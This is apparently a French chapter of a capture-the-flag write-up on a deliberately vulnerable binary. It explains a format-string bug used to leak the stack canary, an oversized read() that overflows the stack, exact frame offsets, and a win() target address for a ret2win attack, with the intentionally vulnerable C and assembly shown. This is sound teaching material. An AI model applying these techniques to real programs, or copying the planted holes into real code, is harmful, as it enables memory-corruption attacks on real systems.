# 02 — Les deux vulnérabilités

## 1. Format string dans `custom()`

```c
static void custom(void)
{
    char name[0x14];

    memset(name, 0, sizeof name);
    printf("\n[!] Enter name for your Power-Up: ");
    read_line(name, sizeof name);          /* max 19 caractères + NUL */

    printf("\n[!] You start the race with: ");
    printf(name);                          /* <-- BUG */
}
```

`name` est contrôlé par le joueur et utilisé directement comme chaîne de
format. Toutes les conversions de `printf` sont donc disponibles :
`%p`, `%s`, `%x`, `%n`, etc.

Ici, `%s` et `%n` ne sont pas nécessaires. Le but est de lire la pile :

```
[!] Enter name for your Power-Up: %13$p
[!] You start the race with: 0xca00cee7dcbf5300
```

### Pourquoi `%N$p` ?

`printf` reçoit ses arguments variadiques dans les registres puis sur la
pile. Avec `%N$p`, on demande directement le N-ième. Les cinq premiers
arguments (après le format) sont dans `rsi`, `rdx`, `rcx`, `r8`, `r9` ;
`%6$p` correspond au premier mot de pile au-dessus de l'adresse de retour,
`%7$p` au suivant, etc.

Le canary de `custom()` se trouve à une distance fixe du `rsp` au moment
de l'appel à `printf`. Cette distance dépend du compilateur, de
l'optimisation et des registres sauvegardés. C'est pourquoi l'exploit ne
code **pas** le slot en dur : il scanne les valeurs et reconnaît la forme
d'un canary.

### Reconnaître un canary

Un canary glibc :

* a son octet de poids faible à `0x00` (terminateur de chaîne) ;
* est constitué d'octets aléatoires, donc ses deux octets de poids fort
  sont presque toujours non nuls ;
* n'est pas une adresse canonique (`0x00007f...`, `0x000055...`).

Le filtre de l'exploit :

```python
value & 0xFF != 0        -> rejet
value >> 48 == 0         -> rejet (pointeur utilisateur)
value < 0x1000000000000  -> rejet (trop petit)
```

Sur la build de référence, le canary apparaît en `%13$p`. Sur une build
GCC/Ubuntu, il peut être en `%11$p` ou `%15$p` : le scan s'en occupe.

### Pourquoi le nom est-il limité à 19 octets ?

Le buffer fait `0x14 = 20` octets et `read_line` réserve le dernier pour
le NUL. Cela suffit largement pour `%13$p` (5 caractères + newline) et
évite de transformer la faille format string en débordement immédiat.

## 2. Débordement de pile dans `race()`

`race()` appelle `vulnerable_read()` après les sept virages :

```c
printf("[*] Please tell us a few things about your race: ");
vulnerable_read();
```

`src/vuln.S` implémente exactement :

```c
void vulnerable_read(void)
{
    char buf[0x20];
    uint64_t guard = __readfsqword(0x28);

    read(0, buf, 0x88);          /* 136 octets dans 32 */

    if (guard != __readfsqword(0x28))
        __stack_chk_fail();
}
```

En assembleur, la frame est figée :

```asm
vulnerable_read:
    pushq   %rbp
    movq    %rsp, %rbp
    subq    $0x30, %rsp
    movq    %fs:0x28, %rax
    movq    %rax, -0x8(%rbp)     # canary juste après buf
    xorl    %edi, %edi
    leaq    -0x28(%rbp), %rsi    # buf
    movl    $0x88, %edx          # 136 octets
    call    read@PLT
    ...
```

Conséquences :

* `read` accepte jusqu'à `0x88` octets, soit 96 octets de trop ;
* la distance `buf -> canary` est exactement `0x20` ;
* `buf -> saved rbp` vaut `0x28`, `buf -> return` vaut `0x30`.

Sans la fuite du canary, le `read` écrase le canary et
`__stack_chk_fail()` termine le processus avant le `ret`. Avec la fuite,
on réécrit la même valeur et le contrôle passe.

## 3. La cible : `win()`

```c
__attribute__((noinline, used))
void win(void)
{
    int fd = open("flag.txt", O_RDONLY);
    ...
    while ((n = read(fd, buffer, sizeof buffer)) > 0)
        write(STDOUT_FILENO, buffer, n);
    _exit(0);
}
```

`win()` n'est appelée nulle part : elle existe uniquement pour être la
cible du `ret2win`. Le binaire est non-PIE, donc son adresse est stable
et se lit avec `nm` :

```console
$ nm -n build/ret2kart | grep -E ' win$| kart_ret$'
0000000000401df0 T win
0000000000402463 T kart_ret
```

Le prochain chapitre détaille la frame et l'alignement.
